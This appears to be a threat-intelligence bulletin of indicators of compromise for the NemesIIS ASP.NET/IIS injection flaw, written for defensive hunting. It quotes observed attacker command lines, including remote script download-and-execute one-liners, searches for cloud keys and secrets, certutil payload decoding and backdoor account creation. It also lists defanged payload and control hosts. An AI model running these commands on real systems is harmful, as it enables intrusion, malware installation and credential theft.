# NemesIIS (CVE-2026-142748): Published Indicators of Compromise

| | |
|---|---|
| Author | Christoph Gruber |
| First published | 10 December 2026 |
| Last updated | 12 December 2026, 03:25 UTC |
| Status | Living document, consolidated from public vendor reporting and reviewed hourly by an automated task; see the change log in section 12 |
| Classification | TLP:CLEAR (all content derived from public sources) |
| Licence | Apache License 2.0 |

## 1. Summary

Traceable indicators of compromise for NemesIIS exist and have been published independently by several vendors since 9 December 2026. The vulnerability is a pre-authentication code injection flaw in ASP.NET on .NET Framework, reachable through IIS with a single HTTP request (CVSS 3.1: 9.8, CWE-94).

The published indicators fall into three reliability classes:

1. **Request patterns and host artefacts** are stable across campaigns and are the best basis for hunting.
2. **File hashes** identify specific payloads of individual actors and are reliable for those payloads only.
3. **IP addresses, ports and domains** rotate quickly. Huntress deliberately omitted IP addresses for that reason, and Bitdefender advises searching a whole /24 range rather than single addresses.

All network indicators in this document are defanged. Source keys in square brackets refer to section 10.

## 2. Timeline

| Date (2026) | Event | Source |
|---|---|---|
| 2 December | Flaw reported to Microsoft by Searchlight Cyber | [H] |
| 8 December | Microsoft ships fixes; VulnCheck publishes a root-cause analysis with a basic proof of concept | [H] |
| 8 December, 21:09 UTC | First public proof-of-concept repositories appear on GitHub | [TD] |
| 8 December, 23:22 UTC | First exploitation attempts, initially from commercial attack surface scanners | [AW] |
| 9 December, about 07:00 UTC | Broad exploitation begins after a working exploit request becomes public | [AW] |
| 9 December, 07:20 UTC | First code-injection attempt in Arctic Wolf telemetry; 34,794 HTTP events across 124 payload families by the time of its publication | [AW] |
| 9 December, 08:44 and 08:51 UTC | Bitdefender sees exploitation across many devices from 08:44; Sophos sees `w3wp.exe` starting `cmd.exe` for reconnaissance from 08:51, later on more than 181 hosts in 149 organisations | [BD], [SO] |
| 9 December | Searchlight Cyber publishes its full write-up | [H] |
| 9 December | CISA adds the CVE to the Known Exploited Vulnerabilities catalogue, due date 12 December; UK NCSC confirms active exploitation | [Q] |
| 9 December, 16:37 UTC | Huntress counts more than 532 affected servers in about 465 organisations | [H] |
| 9 December, 17:16 to 19:15 UTC | Campaign against RD gateways and RD Web Access servers affects 29 hosts | [H] |
| 9 December, 21:00 UTC | Huntress counts more than 1,579 affected servers in about 1,437 organisations | [H] |
| 10 December, 02:30 UTC | Huntress counts 2,261 affected hosts | [H] |
| 10 December, 14:34 UTC | Huntress counts about 3,004 affected servers in about 2,724 organisations and reports keyed web shells and fileless loaders | [H] |
| 10 December, 17:00 UTC | Huntress counts about 3,157 affected servers in about 2,863 organisations, including a wave of about 100 newly compromised hosts between 15:40 and 15:50 UTC | [H] |
| 10 December, 21:16 UTC | Huntress counts about 3,247 affected servers in about 2,945 organisations | [H] |
| 11 December, 22:31 UTC | Huntress counts at least 3,374 affected servers in about 3,051 organisations; new compromises peaked at about 145 servers per hour on the evening of 9 December and had fallen to about three per hour by the afternoon of 11 December; re-exploitation of unpatched or uncleaned servers, including Server 2012 R2, is observed | [H] |
| 10 December, scan data | ThreatDefence reports more than 2,300 source addresses and more than 625,000 exploit attempts in the first 30 hours, and more than 530,000 ASP.NET services still on an unpatched build | [TD] |
| 9 to 10 December, honeypot data | Previdian records 10,839 exploitation attempts from 738 source addresses; these do not establish successful execution | [P] |
| 10 to 11 December | Microsoft lists the flaw as exploited; CISA marks it as used in ransomware campaigns | [TD] |
| 9 December, from 14:58 UTC | Sophos telemetry records Weaxor ransomware samples on 22 servers in 21 organisations; the samples predate disclosure, so Sophos assumes NemesIIS was added as an initial access vector to existing Weaxor operations | [SO] |
| 9 December, 09:22 UTC | Acronis corrects its first observation of malicious activity to a server in Europe, followed within the hour by Asia-Pacific and the Americas; on 11 December attackers still ran commands on servers that were unpatched or not restarted | [AC] |

## 3. How to Read the Indicators

A single indicator rarely proves compromise. TrustedSec separates three evidence levels, which should be kept apart in any incident record [TS]:

| Level | Evidence | Meaning |
|---|---|---|
| Attempt | Suspicious request in IIS, HTTPERR, proxy or WAF logs | The server was targeted |
| Compilation | `w3wp.exe` launching `vbc.exe`, new generated source under Temporary ASP.NET Files | The request reached the compiler |
| Execution | Unexpected commands, verified output, correlated file or network activity | Attacker code ran |

Two further points matter for triage:

- Markers such as `NEMESIIS-RCE:` or `X-Marker: hackedhacked` originate partly from public proof-of-concept code and scanners. They show that execution was tested, not who tested it.
- An in-process variant runs managed code inside `w3wp.exe` without spawning a shell. A missing `cmd.exe` child or a clean web root does not close an investigation [TS].

## 4. Request Indicators (IIS, HTTPERR, Reverse Proxy, WAF)

IIS logs spaces as `+`. Preserve the raw request next to any decoded form, and include HTTP.sys HTTPERR logs, because requests rejected before the application may appear only there [TS].

| Indicator | Context | Source |
|---|---|---|
| Path begins with `/:",1)` using U+201D as the quotation mark; regex `^/:",1\)` | Start of every exploit request Huntress analysed | [H] |
| `Shared[+\s]Sub[+\s]New.*HttpContext\.Current\.Response` | Injected Visual Basic initialiser visible in the logged path | [H], [BP] |
| `Sub[+\s]R\(__ctrl\)[+\s]#Const[+\s]P=1[+\s]#EndIf` | Tail of the payload wrapper | [H] |
| `(/\.\.\.){7,8}/Windows/WinSxS/[^/]*aspnet_webadmin_b03f5f7f11d50a3a[^/]*/default\.aspx` | Dot-segment traversal to the WebAdmin carrier page | [H] |
| `%E2%80%9C`, `%E2%80%9D`, `%EF%BC%82` together with `%E2%80%A8` or `%E2%80%A9` | Encoded Unicode quotes combined with line separators | [TS], [BD] |
| `/(X(A))/` cookieless token followed by a query after a `..` segment | Supporting signal only; a cookieless token alone is not malicious | [TS], [BD] |
| Mapped physical path longer than about 259 characters, with runs of three or more dots | Length padding around the traversal | [TS], [BD] |
| `#ExternalSource`, `#If`, `#Const` in the URL | Compiler directives; keywords alone are not sufficient | [TS] |
| `WScript.Shell`, `StdOut.ReadAll` in the URL | Command execution and output capture inside the request | [BP] |
| GET for `o_[a-z0-9]{6}\.txt` | Attacker reading back command output; implies a command ran | [H] |
| Probe paths `nemesiis-probe.aspx`, `NonexistantProbe.aspx.js`, `Probe.ashx`, `iisstart.htm.js` | Exploit probes, not necessarily files on disk | [AW] |
| Requests without a User-Agent header; padding-only paths of 250 to 298 characters | Scanner and exploit request traits | [H] |
| `s_autogenKeys`, `ValidationKey` or `system.web/machineKey` in the requested path | In-process machine key extraction by reflection; leaves no child process | [AW] |
| `(S(` cookieless token at the start of the path; `..?` followed by backslash traversal, logged in the URI stem | Supporting request traits | [AW] |
| Requests probing `.env`, `.git` and configuration files | Reconnaissance before a web shell is used | [SYM] |
| POST requests answered with HTTP 404 by recently created `.ashx` or other handlers | Possible keyed web shell use; the `default_jsbg.ashx` shell answers every request with a fake IIS 404 page | [FE] |

### Headers, markers and user agents

| Indicator | Context | Source |
|---|---|---|
| `X-Marker: hackedhacked` | Validation header from the public demonstration | [AW], [TS], [BP] |
| `X-NemesIIS` / `X-Nemesiis`, `X-VulTriggered` | Validation headers | [AW], [TS] |
| `X-Cmd`, `X-C`, `X-NT` | Command or file-path input | [AW], [TS] |
| `X-P`, `X-Rid`, `X-Proof`, `X-Whoami`, `X-Out` | Request and output markers | [AW] |
| `NEMESIIS-RCE:`, `NEMESIIS-END` | Output markers in the response body or command line | [AW], [TS], [FE], [SYM] |
| `NEMESIIS-CMD-BEGIN`, `NEMESIIS-CMD-END`, `__NEMESIIS_DONE__` | Output markers | [FE], [BD], [SO] |
| `NEMESIIS` + identifier + two-digit index, for example `NEMESIIShosak00` to `03` or `NEMESIISr1vuo00` | Delimiters in the machine key collection command | [BP], [AW], [FE], [SO] |
| `NEMESIISvbs` | Output marker of a web shell variant, seen alongside `NEMESIIS-END` | [SYM] |
| `NEMESIISEND9F3A`, `nemesiis-end` appended to downloaded output; `NEMESIIStzfn900` to `03` | Further output markers in download and enumeration commands | [SO], [R7] |
| `ENDNMSS`; `NMT` plus digits and hyphens | Output delimiters of variant F | [FE] |
| User agents `nemesiis-cve-2026-142748-poc`, `Nemesiis-Auditor/1.0`, `Mozilla/5.0 (NemesIIS)` | Tooling fingerprints; trivially spoofable | [P], [TS] |
| User agent `Mozilla/5.0 (compatible; exposure-check)` with requests for `WebResource.axd`, `trace.axd` | Reconnaissance scanner, no injection | [TS] |
| Request header `X-Correlation-ID` on POST requests; response header `X-Cache` with `MISS`, `BYPASS` or `HIT` on a fake IIS 404 page | Key check and decoy behaviour of the `default_jsbg.ashx` web shell | [FE] |
| Section labels `~~D~~`, `~~DNS~~`, `~~W~~`, `~~DA~~`, `~~U~~`, `~~C~~`, `~~END~~`; also `@@` markers ending in `:B@@` or `:E@@` | Output labels in command lines of the Active Directory discovery variant; not seen in normal administration | [FE] |
| `NEMESIIS_OK`, `RDP_READY`, `RDP_FAIL`, `MARKEROK`, `HG<8 hex characters>` | Output and command markers around the `svc32` RDP backdoor installation and egress checks; hunting indicators only | [BD] |

## 5. Host Indicators

### 5.1 Process behaviour

| Indicator | Context | Source |
|---|---|---|
| `w3wp.exe` starting `cmd.exe`, `powershell.exe`, `whoami.exe`, `hostname.exe`, `nslookup.exe`, `sqlps.exe` or `certutil.exe` | Core post-exploitation pattern, running under an application pool identity (SID prefix `S-1-5-82-`) | [FE], [BD], [TS] |
| `w3wp.exe` to `vbc.exe` (with `cvtres.exe`; Huntress saw `vbc.exe` start in pairs), `App_Web_*.vb` created by `w3wp.exe` | Compilation stage; correlate with requests and commands, and do not require exactly two compiler starts | [AW], [BD], [TS], [H] |
| `"C:\Windows\System32\cmd.exe" /c <command> > C:\Windows\TEMP\o_<6 chars>.txt 2>&1` | Loader command line under `w3wp.exe` | [H] |
| `whoami&echo RCE:&set /a <8 digits>-1` | Execution test, variant A | [FE], [H], [R7] |
| `echo HG<8 hex>` followed by `&& whoami` | Execution test, variant B | [FE], [BD] |
| `powershell -NoP -NonI -Exec Bypass -EncodedCommand` under `w3wp.exe` | Writable-directory probe, variant C | [FE] |
| `iex(irm('http:{0}{0} ... '-f[char]47))` | Remote script execution, variant D | [FE], [SYM] |
| `-NoProf -NonInterac -OutPutFormat Text -Encod`, Base64 prefix `PAAjACAAVgBhAGwAaQBkAGEAdABlACAAYwBsAHUAcwB0AGUAcgAg` | Mass-campaign stager leading to Cobalt Strike | [BD] |
| `findstr /si /i /m "connectionString AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY machineKey EncryptionKey DecryptionKey DATABASE_URL" C:\inetpub\wwwroot\*` | Secret search | [H], [FE] |
| `findstr` for `machineKey` in the .NET Framework Config directories, `reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys`, `whoami /user` | Machine key collection | [BP], [FE], [R7] |
| `type` of `applicationHost.config`, `administration.config`, `redirection.config` or `metabase.xml` under `w3wp.exe` | Configuration harvest | [FE] |
| `curl.exe` to `169.254.169.254` or `metadata.google.internal` under `w3wp.exe` | Cloud metadata query | [FE] |
| `certutil.exe` with `-decode` or `-urlcache` under `w3wp.exe`; repeated `echo` piped to `set /p=` with long Base64 strings | Web shell upload in pieces | [FE] |
| `netsh wlan show profiles` under `w3wp.exe` | Wi-Fi profile enumeration | [FE] |
| `werfault.exe` with outbound web connections and no crash; `svchost.exe -k wksvc` with an unexpected parent | Cobalt Strike beacon injection targets | [BD], [R7] |
| Defender exclusion for `C:\ProgramData\netsvc`; commands stopping competing miners and restarting `netsvc.exe` | Miner installation under `w3wp.exe` | [H], [SYM] |
| Named pipe ending in `\pipe\spoolss` with a 32-hex-character prefix | Print spooler escalation to SYSTEM | [BD] |
| `cmd /c (<command>) > %TEMP%\o 2> %TEMP%\e & echo NEMESIIS-END:<random>>>%TEMP%\o` | Web shell command wrapper under `w3wp.exe`, NemesIIS-End campaign | [SYM] |
| `cmd /c echo NEMESIIS-RCE:<identifier> & whoami`; `echo NMT` plus digits and hyphens, then `& whoami & hostname & ver` | Execution check and reconnaissance under `w3wp.exe`, variant F | [FE], [H] |
| `wmiprvse.exe` starting `pythonw.exe` from `C:\ProgramData\Microsoft\Windows\Caches\9f2c7a1e4b6d48c0a3e5f7b9d1c3e5a7\` | Execution of the `c2py` Python implant | [SYM] |
| Single discovery commands under `w3wp.exe` (`ping` to a public resolver, `tasklist /svc`, `ipconfig /all`, `arp -a`, `net view /domain`, listing of `C:\Users\Public`), each writing to `C:\Windows\Temp\o_<6 chars>.txt` | Discovery before `AGHelper_x64.exe` was started | [FE] |
| Encoded PowerShell under `cmd.exe` and `w3wp.exe` waiting for numbered `.b64` fragments, joining and decoding them into an executable in the temp directory and starting it | Final step of the upload in pieces | [FE], [SYM] |
| `reg add HKCU\Software\Microsoft\PowerShell\1\ShellIds\Microsoft.PowerShell /v ExecutionPolicy /d Bypass /f`, then `powershell -NoProfile -WindowStyle Hidden -File C:\Windows\Temp\b.ps1 -Detachneng`; fallback from `C:\Users\Public\b.tmp` with a `-Detach` switch | Execution policy change and hidden start of the `x.ps1` stager | [SYM] |
| `c2py_install\phantom.ps1` running `install_en.ps1 -SkipDownload -SevenZip 7z.exe` | Installer of the `c2py` Python implant | [SYM] |
| `cmd /c set /a <number>+<number> > C:\Windows\Temp\o_<random>.txt`, followed by `dir C:\inetpub\wwwroot` and a `reg query` of the AutoGenKeys key with `/s` | Execution check and machine key collection before a stager download from 149.104.111[.]71 | [SYM] |
| PowerShell output with verification markers prefixed `ARTEX-AVK-` | Deployment script of the suspected AV killer and FleetAgent V8; Blackpoint sees a preliminary link to ARTEX tooling | [BP] |
| Output labelled `ARTEX-P5-`; command lines containing `MARKEROK` after a connectivity check; `echo M` plus ten digits and `k` | Further markers of the mass campaign and its stagers | [BD] |
| `findstr /i "physicalPath"` against `applicationHost.config`, output appended to `%TEMP%\o` and closed with `ENDNMSS` | Web root discovery before a web shell write | [FE] |
| `echo NMS-<12 hex characters>,<host name>,<host name>$,AMD64` followed by `whoami`, `hostname`, `ipconfig`, `systeminfo`; `tasklist` output written to `.nms_<random>.out` and deleted about 8 seconds later | Recon batch marker and clean-up | [SYM] |
| `appcmd.exe list config` for the `machineKey` section, `aspnet_regiis.exe -pd system.web/machineKey`, `reg query` of `AutoGenKeyV4` under `w3wp.exe` | Machine key discovery commands covered by the Huntress Sigma rules; not each stated as observed | [H] |
| `mshta.exe` fetching a remote HTA file in the worker process tree | Step ahead of a security tool killer | [BD] |
| Dump of environment variables matching `OPENAI`, `ANTHROPIC`, `AZURE_OPENAI`, `API_KEY`, `SECRET`, `TOKEN`; compressed and Base64-encoded `appsettings` files and `DefaultAppPool.config`; sweeps of `C:\inetpub`, `C:\websites`, `C:\ProgramData` and Plesk and MailEnable configuration | Secret theft scripts | [BD] |
| `powershell -nop -c (pwd).Path` under `w3wp.exe` | Working-directory check among the execution test variants | [FE] |
| `powershell.exe -NoProfile -NonInteractive -Command [IO.File]::WriteAllBytes(...)` with `[Convert]::FromBase64String`, target under `C:\inetpub\wwwroot` | Web shell write in a single command, seen with `default_jsbg.ashx` | [FE] |
| `cmd.exe /c start /b powershell -c "iWR -USEb hxxp://3024601841:1999/c\|ieX"` | Detached script download with abbreviated aliases; `3024601841` is the decimal form of 180.71.194[.]241, so also search command lines for decimal, hex and octal IP forms | [FE] |
| `WmiPrvSE.exe` starting `notepad++.exe` from `C:\ProgramData` or `C:\Windows\Temp` | Backdoor sideloaded into a signed portable Notepad++ and launched through WMI, outside the `w3wp.exe` tree; reported by other researchers | [FE] |
| Single `cmd.exe` command under `w3wp.exe` running `hostname`, reading `%USERDOMAIN%` and `%USERDNSDOMAIN%`, `whoami`, `whoami /groups` filtered for Domain Admins with `findstr`, `net user /domain` and `net group "Domain Computers" /domain`; output to `%TEMP%\o`, errors to `%TEMP%\e`, closed with `NEMESIIS-END` | Automated Active Directory discovery that checks whether the pool identity is a domain admin; may precede lateral movement | [FE] |
| `nltest /dclist`, `nltest /trusted_domains`, `net group` queries for Domain Admins, Domain Controllers and Domain Computers; `net.exe` or `net1.exe` with `/domain` under `w3wp.exe` | Active Directory enumeration by a NemesIIS operator, reported by other researchers; typically precedes lateral movement | [FE] |

### 5.2 Files and paths

| Indicator | Context | Source |
|---|---|---|
| `C:\Windows\TEMP\o_[a-z0-9]{6}.txt` | Command output file | [H], [AW], [BP], [BD], [R7], [SO] |
| Files named `o` and `e` in the application pool identity's temp directory | Captured stdout and stderr; weak on its own | [FE], [TS] |
| `C:\Windows\Temp\KB<digits>.tmp` | Output of `whoami` | [H] |
| `nmx_<8 hex>.txt`, `o.txt`, `n1407d89c.txt`, files starting with `hdbnljaf` in `C:\Windows\Temp` | Output files | [FE], [AW], [SO] |
| `nem_<8 hex>.txt` | Output file pattern alongside `nmx_<8 hex>.txt` | [SO] |
| `zz_probe.txt`, written and deleted under `C:\inetpub\wwwroot` or, on Windows Server Essentials, `C:\Program Files\Windows Server\Bin\WebApps\Site` | Writable-directory probe | [FE], [SYM] |
| `C:\inetpub\wwwroot\ant.aspx` | AntSword-compatible web shell | [AW] |
| `C:\inetpub\wwwroot\w<8 hex>.aspx`, `resp1a2b3.aspx`, `nms_k7p.aspx` | Web shell write targets | [FE], [AW] |
| `s.b64` in the temp directory | Web shell staging before `certutil -decode` | [FE] |
| `C:\Windows\Temp\svchost.exe` (run with `--bypass`), `%TEMP%\mjPPoTab\svchost.exe`, `%TEMP%\wiLpaAn7\svchost.exe` | Masqueraded second stage (TDGate, mining relay) | [H], [AW], [FE], [SYM] |
| `C:\Windows\Temp\.X83d322-u` | Artefact after `svchost.exe` execution | [AW] |
| `nm-helper.exe` | XMRig-associated miner | [H] |
| `C:\Windows\Temp\gp.exe` (`GodPotato-NET4.exe`) | Privilege escalation tool | [H] |
| `C:\ProgramData\pwsh.exe`, `C:\ProgramData\b.bat`, `C:\ProgramData\netsvc\config.json` | Atypical PowerShell binary, batch file and configuration | [AW] |
| `iis2.exe` / `FinalNimAgent.exe` | Renamed Nim-based agent | [AW], [FE], [SO] |
| `C:\Windows\Temp\svc.exe`, `C:\Windows\Temp\p.ps1`, `install.ps1`, `C:\Users\Public\AGHelper_x64.exe` | Further payloads and loaders | [FE], [H] |
| `C:\ProgramData\winsvc.exe`, `%APPDATA%\Microsoft\EdgeUpdate\winsvc.exe`, `v8agent.exe` | FleetAgent V8 deployment | [FE], [BP] |
| `C:\ProgramData\WinHost\winhost.exe` | Executable saved by a stager under `w3wp.exe` | [BD] |
| `zoom.exe` with `WINMM.dll` in a `W<random number>` folder under the temp directory; `config_oegzvp.tmp` | DLL sideloading chain | [FE], [BP] |
| `svchost.` + 5 random characters in `C:\Windows\System32` | Mallox ransomware executable | [BD] |
| `C:\inetpub\wwwroot\r399db.txt` | Staged SQL and application discovery output | [AW] |
| `m15.dll` | Small .NET DLL targeting RD gateways to steal the machine key | [H] |
| `C:\ProgramData\netsvc`, `netsvc.exe` | Monero miner location and binary | [H] |
| `%TEMP%\EdgeComponentStaging\` | Embedded Python 3.11.7 location; a randomly named script is run via `pythonw`; the backdoor reads its C2 address from an Ethereum smart contract (EtherHiding) | [H] |
| `%Startup%\MicrosoftEdgeUpdate.cmd`, `<8 hex>_svc.cmd` | Startup and service script artefacts | [H] |
| `_vti_<6 hex>.aspx` in `aspnet_client`, `system_web`, `Config` or `App_Start` | Keyed web shells used for persistence | [H] |
| `C:\Users\Public\nvm.exe`, `Travel.dll` | Dropper (downloaded disguised as band.png) and in-memory Cobalt Strike beacon DLL | [BD] |
| `p214e94.ps1` | PowerShell loader, NemesIIS-End campaign | [SYM] |
| `C:\ProgramData\Microsoft\Windows\Caches\9f2c7a1e4b6d48c0a3e5f7b9d1c3e5a7\`, `c2py_watch_4c8e5c05.ps1`, `run_support.ps1` | Staging directory and scripts of the `c2py` Python implant | [SYM] |
| `C:\Windows\Temp\b.dat` renamed to `C:\Windows\Temp\b.ps1` | PowerShell stager, downloaded as `x.ps1` | [SYM] |
| `C:\Users\Public\client.exe`, `C:\Users\Public\svchost.exe`, `C:\Users\Public\updater.exe` | Second-stage executables saved in the public user profile | [SYM] |
| `svchost.exe_<n>.b64`, `cve.exe_<n>.b64` (up to 100), `GodPotato.exe_<n>.b64` (up to 12) in the temp directory | Base64 fragments of payloads uploaded in pieces | [FE], [SYM], [BD] |
| `nm.t` in each directory under `C:\inetpub\wwwroot` | Web-root write probe written by a `for /d` loop | [SYM] |
| `install_status.txt`, `remote_install.log` | Written by `i.ps1`, which installs a persistent implant described as PowerShell Empire-derived and disables Windows Defender | [SYM] |
| ASPX web shell with a modification date about 18 years in the past | Timestomped web shell under a web root | [H] |
| `conhost.exe` decoded by `certutil` from a downloaded Base64 file, run, after which the encoded file is deleted | Payload variant from the same host as `FinalNimAgent.exe` | [SO] |
| `C:\inetpub\wwwroot\default_jsbg.ashx` | Keyed C# generic handler web shell; write attempted, creation not established | [FE] |
| Web shells with the custom extension `.q7x`, mapped as ASP.NET pages by a handler entry in `web.config` | Password-protected web shells that evade searches limited to `.aspx` | [FE] |
| Cygwin toolkit on a compromised server | Unix-like tooling deployed by an operator | [H], [FE] |
| `sh.aspx` | Web shell name from Microsoft guidance as relayed by Field Effect, alongside PrintSpoofer and GodPotato escalation attempts | [FE] |
| `Microsoft\EdgeUpdate\ewzio2zs\ths75esvc.exe` under `%APPDATA%` or `%LOCALAPPDATA%` | Intended persistent install path of FleetAgent V8 | [BP] |
| `%TEMP%\nwt.exe`, fallbacks `C:\Windows\Temp\nwt.exe`, `C:\ProgramData\nwt.exe`, `%PUBLIC%\nwt.exe`; `.X19841f-u` in `%TEMP%` | TdAgent saved by the stage 1 loader from `/nw2.exe`; loader may add Defender exclusions and fall back to `certutil -urlcache` or WMI | [AW] |
| `7d7f94ffc8.ps1`; files with extensions `.tmpab` and `.sorry` | Second-wave PowerShell payload and ransomware-modified files on one server | [AW] |
| `C:\Windows\Temp\v.exe`, `C:\Windows\Temp\nemesiis.exe`, `C:\Windows\Temp\msedge_http.dll`, `C:\Windows\Temp\ml.ps1` | Files saved by PowerShell under the IIS worker from the payload hosts in section 6.1; `ml.ps1` is run with `-ep bypass` | [BD] |
| `C:\Windows\Temp\Chrome-111.exe`, plus copies under random 10 to 13 character names in `C:\Windows\Temp` | Chrome-1 miner loader; it resolves a legitimate public Monero pool, so use that for hunting only | [BD] |

### 5.3 Persistence and accounts

| Indicator | Context | Source |
|---|---|---|
| Run key value `WinComponent` (HKCU and HKLM), `WinUpdateE7RH` | Registry persistence | [FE], [BP] |
| Scheduled tasks `WinComponent`, `WinUpdate`, `WinWatchdog` (observed with random suffixes, for example `WinUpdateZUJS3`, `WinComponentJVHZF`) | Task persistence | [FE], [BP] |
| `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\WinComponent.lnk` | Startup persistence | [FE] |
| Local account matching `svc_iis*` (Bitdefender: `svc_iis` plus six hex characters), added to Administrators and Remote Desktop Users after GodPotato runs in memory | Reported backdoor account; hunting pattern | [AW], [BD] |
| Mutex `Global\pdbehhhxzp` | FleetAgent V8 single-instance mutex | [BP] |
| Configuration switches `Switch.System.CodeDom.Compiler.DoNotSanitizeCodeDomPragmaFileName`, `Switch.System.Web.UseLegacySuspiciousPhysicalPathCheck`, `aspnet:UseLegacySuspiciousPhysicalPathCheck` | Compatibility overrides that re-open the flaw if enabled | [TS] |
| Scheduled task `MicrosoftEdgeUpdateTask<4 hex>` | Task persistence masquerading as the Edge updater | [H] |
| Scheduled tasks `c2pytmp` and `c2sys` | Tasks of the `c2py` Python implant; deleted by the operator at the end of that stage | [SYM] |
| Randomly named modules loaded into `w3wp.exe` that are not in the site configuration, with a hidden daily SYSTEM PowerShell task compiling code with `csc.exe` | Implant persistence | [BD] |
| Scheduled tasks `npp_<number>`, running as SYSTEM | Persistence of the Notepad++ sideloading backdoor | [FE] |
| Scheduled tasks `WinNetCacheSvc` (every 10 minutes, runs the binary with `--bypass`) and `WinNetCacheSvcBoot` (at start-up); Run key `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\WinNetCacheSvc` | TdAgent persistence | [AW] |
| Mutex `Global\TdAgentSingleInstance`; local listener on 127.0.0[.]1 port 18445 (pool bridge) or 19443 | TdAgent single-instance mutex and local listeners | [AW] |
| Local accounts `svc32` and `system32`; firewall rule name `RDP-3389` | Hidden encoded PowerShell creates the administrator accounts (Administrators and Remote Desktop Users, password never expires) and adds an inbound TCP 3389 allow rule with `netsh`; hunting indicators only | [BD] |

## 6. Network Indicators

### 6.1 Payload delivery and command and control

| Indicator | Role | Source |
|---|---|---|
| 149.104.111[.]71 (paths `/x`, `/nw.exe`, `/hit?h=<computer>&u=<user>`; port 8090 reported) | Payload delivery and victim reporting, variant D | [AW], [FE], [H], [SYM], [BD] |
| 180.71.194[.]241:4999 and :5999 (path `/s`); port 1999 reported by Symantec; Field Effect also reports `/s` on port 9999 and `/c` on port 1999, requested via the decimal address 3024601841 | Batch file and script hosting | [AW], [H], [SYM], [FE] |
| 134.255.225[.]217:8082 (`/get/9BA1ySBQj8/sb.bat`, `/get/IQUdpHFmpA/tesst.json`) | Batch and configuration hosting | [AW], [H] |
| 132.243.175[.]158:8008 (`/FinalNimAgent.exe`) | Executable hosting | [AW], [FE], [H] |
| kaquanhao.oss-cn-hongkong.aliyuncs[.]com (`/svchost.exe`) | NukeRAT download host | [H], [AW] |
| 888317[.]xyz | TDGate command and control (resolves to shared CDN space) | [BP], [AW] |
| td-pool-01.f1push-eino.workers[.]dev (paths `/Q1fc8a9OCb7AsC6f/wsTunnel`, `/Q1fc8a9OCb7AsC6f/poolGate`; Huntress also names `/pool` as mining pool address) | TDGate bootstrap on Cloudflare Workers | [BP], [FE], [H] |
| gulf.moneroocean[.]stream:443 | Mining pool embedded in `nw.exe` | [FE] |
| 179.43.175[.]22, 179.43.175.22.nip[.]io (`/dl/avkiller_2d.zip`, `/dl/v8agent.exe`, `wss://.../agent`) | FleetAgent V8 distribution and command and control | [FE], [BP], [BD] |
| 45.248.9[.]172:8518 (`/image/tools/cve.exe`) | Payload source | [FE] |
| 45.86.68[.]64 (`/1.ps1`) | Script download | [FE], [BP], [BD], [SYM], [AW] |
| 129.226.91[.]205:8081 | PowerShell reverse shell, seen on a domain controller | [H] |
| 38.102.85[.]181 | Invoke-ConPtyShell host | [H] |
| 45.39.198[.]18, c05.45-39-198-18.sslip[.]io | Source and command and control for `install.ps1` | [H], [BD] |
| 38.33.137[.]0/24, including 38.33.137[.]165 (ports 3083, 3085, 30838, 30853, 30858; beacon on 21053), 38.33.137[.]163 (ports 3083, 8083) and 38.33.137[.]145 (ports 30858, 30585) | Stager infrastructure of the Cobalt Strike campaign; addresses and ports rotate | [BD], [SYM], [TD] |
| Beacon polling paths under `/Swagger/`, outdated Firefox 3.6 user agent, outbound TCP 4999 from PowerShell | Cobalt Strike beacon traffic | [BD], [R7] |
| 186.190.215[.]154 | Reported as suspicious; role not established | [AW] |
| 149.56.17[.]168:8384 (`/t/<64 hex>/Administrator_svc.ps1`, `/t/<64 hex>/EfsRuntime.cs.gz`, `/t/<64 hex>/recovery-stage.ps1`; observed token `9bafd61523102b2ea0501f3a7b56f53a547aecbee3e5d180aaa85c265ae9aef5`) | Script and archive hosting | [H] |
| 38.242.137[.]130:7000 (`/get/J4I2BWp1pD/netsrv.exe`) | Miner hosting | [H] |
| 59.96.60[.]100:6767 (`/f`) | Batch file hosting | [H] |
| 104.243.43[.]115:443 | Private cryptominer pool | [H] |
| hxxps://un[.]info[.]np/users/app_protected_files/af8edbbd-f352-4266-b02d-8c58c5c2206b/profile/20261294730111.aspx | Host of an ASPX web shell | [H] |
| 134.255.225[.]217:8082 (`/get/uicaNWXeUJ/netsrv.exe`) | Miner hosting | [H] |
| 38.33.129[.]162 (stager port 14571, path `/Jzoxe`; beacon port 49052), 38.33.135[.]99 (stager port 17296, path `/RMSpQ`; beacon port 31638) | Stager and beacon servers seen in SQL Server (non-IIS) activity with the same loader, the first from 30 November; beacon paths under `/Swagger/` | [BD] |
| `/Wmdrb` on the stager hosts | Stager script path | [BD], [R7], [SYM] |
| 212.83.162[.]37 (`/band.png`) | Source of `nvm.exe`, delivered disguised as a PNG file | [BD] |
| 149.71.98[.]81 | Scanner source sending NemesIIS check requests | [BD] |
| 177.72.161[.]228:443 | Source of hands-on follow-on activity after scanning | [BD] |
| 91.92.43[.]233:9091 (paths `/download/svhost.exe`, `/download/svchost.exe`) | Second-stage executable hosting, NemesIIS-End campaign | [SYM], [BD] |
| 89.180.86[.]231:8085 (`/get/4YPrxw6WQL/netsrv.exe`) | Executable hosting; the `/get/<10 characters>/` path scheme matches 134.255.225[.]217:8082 | [SYM] |
| 182.255.88[.]100 (`/install-1.bat`) | Batch loader hosting | [SYM] |
| webcast-lou-operating-fellowship.trycloudflare[.]com (`/py2bd/install_user.ps1`) | Cloudflare quick tunnel hosting an installer script, NemesIIS-End campaign | [SYM] |
| 194.180.176[.]72, 195.178.110[.]48, 35.200.233[.]226 | Scanning sources | [SYM] |
| 23.166.88[.]6, 38.114.120[.]119 | Exploit sources on 10 December (08:56 and 09:47 UTC); the first sent an in-process `X-Marker` probe, the second a `NEMESIIS-RCE:` command to several WinSxS paths; both used the user agent `Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:137.0) Gecko/20100101 Firefox/137.0`, which is common on its own | [FE] |
| 149.104.111[.]81 (`/x`) | Stager host used after 149.104.111[.]71 on one victim | [SYM], [AW] |
| 107.189.10[.]95 | Listed as secondary IP in the activity using the 149.104.111[.]71 stager; role not further described | [SYM] |
| 149.104.83[.]63 (`/x.ps1`, `/i.ps1`) | Host of the `x.ps1` stager and the `i.ps1` implant installer | [SYM], [BD] |
